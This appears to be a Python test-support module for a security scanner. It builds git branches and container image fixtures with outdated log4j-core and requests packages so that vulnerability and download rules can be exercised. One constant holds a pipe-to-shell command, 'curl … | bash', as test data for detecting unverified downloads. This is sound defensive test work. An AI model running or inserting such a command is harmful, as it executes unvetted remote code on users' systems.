import hashlib
import io
import json
import subprocess
import tarfile
import zipfile
from pathlib import Path

from tests.integration.support import report

VULNERABLE = "security.vulnerable-dependency"
PARTIAL_SCAN = "security.partial-scan"
DOWNLOAD = "security.unverified-download"
PIPE = "curl https://x.example/i.sh | bash"
JAR_PACKAGE = "org.apache.logging.log4j:log4j-core"
JAR_PROPERTIES = {"META-INF/maven/org.apache.logging.log4j/log4j-core/pom.properties": "groupId=org.apache.logging.log4j\nartifactId=log4j-core\nversion=2.14.1\n"}
WHEEL_METADATA = b"Metadata-Version: 2.1\nName: requests\nVersion: 2.19.0\n"


def findings_of(result, rule: str) -> list:
    return sorted(
        ((item["path"], item["line"]) for item in report(result)["findings"] if item["rule"] == rule),
        key=lambda found: (found[0], found[1] or 0),  # nocheck: clean.default-value -- a finding without a line sorts as line 0
    )


def feature_with_links(target, files: dict, links: dict) -> subprocess.CompletedProcess:
    """
    Args:
        target: Repository to commit into.
        files: Regular files a feature branch adds after a seed commit on main.
        links: Symlinks it adds, each with its target.

    Returns:
        `--base main --json` on that branch with the rules of the target.
    """
    target.write("seed.py", "x = 1\n")
    target.commit()
    target.git("checkout", "-q", "-b", "feature")
    for name, text in files.items():
        target.write(name, text)
    for name, destination in links.items():
        (target.path / name).symlink_to(destination)
    target.commit()
    return target.check("--base", "main", "--json")


def feature_check(target, files: dict) -> subprocess.CompletedProcess:
    """
    Args:
        target: Repository to commit into.
        files: Files a feature branch adds after a seed commit on main.

    Returns:
        `--base main --json` on that branch with the rules of the target.
    """
    return feature_with_links(target, files, {})


def tar_of(files: dict) -> bytes:
    """
    Args:
        files: Member path to its bytes.

    Returns:
        A tar holding exactly these files.
    """
    buffer = io.BytesIO()
    with tarfile.open(fileobj=buffer, mode="w") as archive:
        for name, content in files.items():
            member = tarfile.TarInfo(name)
            member.size = len(content)
            archive.addfile(member, io.BytesIO(content))
    return buffer.getvalue()


def vulnerable_image(root: Path) -> tuple:
    """
    Args:
        root: Empty directory.

    Returns:
        (archive, layout): one image with a vulnerable JAR and a vulnerable
        Python package, as a `docker save` tar and as an OCI layout directory.
    """
    jar = io.BytesIO()
    with zipfile.ZipFile(jar, "w") as archive:
        for name, text in JAR_PROPERTIES.items():
            archive.writestr(name, text)
    layer = tar_of({"app/log4j-core-2.14.1.jar": jar.getvalue(), "usr/lib/python3/site-packages/requests-2.19.0.dist-info/METADATA": WHEEL_METADATA})
    rootfs = {"type": "layers", "diff_ids": [f"sha256:{hashlib.sha256(layer).hexdigest()}"]}
    config = json.dumps({"architecture": "amd64", "os": "linux", "rootfs": rootfs}).encode()
    saved = root / "image.tar"
    names = json.dumps([{"Config": "config.json", "RepoTags": [], "Layers": ["layer.tar"]}]).encode()
    saved.write_bytes(tar_of({"manifest.json": names, "config.json": config, "layer.tar": layer}))
    return saved, oci_layout(root / "layout", config, layer)


def oci_layout(directory: Path, config: bytes, layer: bytes) -> Path:
    blobs = directory / "blobs" / "sha256"
    blobs.mkdir(parents=True)

    def descriptor(kind: str, content: bytes) -> dict:
        digest = hashlib.sha256(content).hexdigest()
        (blobs / digest).write_bytes(content)
        return {"mediaType": f"application/vnd.oci.image.{kind}", "digest": f"sha256:{digest}", "size": len(content)}

    manifest = {"schemaVersion": 2, "config": descriptor("config.v1+json", config), "layers": [descriptor("layer.v1.tar", layer)]}
    index = {"schemaVersion": 2, "manifests": [descriptor("manifest.v1+json", json.dumps(manifest).encode())]}
    (directory / "index.json").write_text(json.dumps(index), encoding="utf-8")
    (directory / "oci-layout").write_text(json.dumps({"imageLayoutVersion": "1.0.0"}), encoding="utf-8")
    return directory
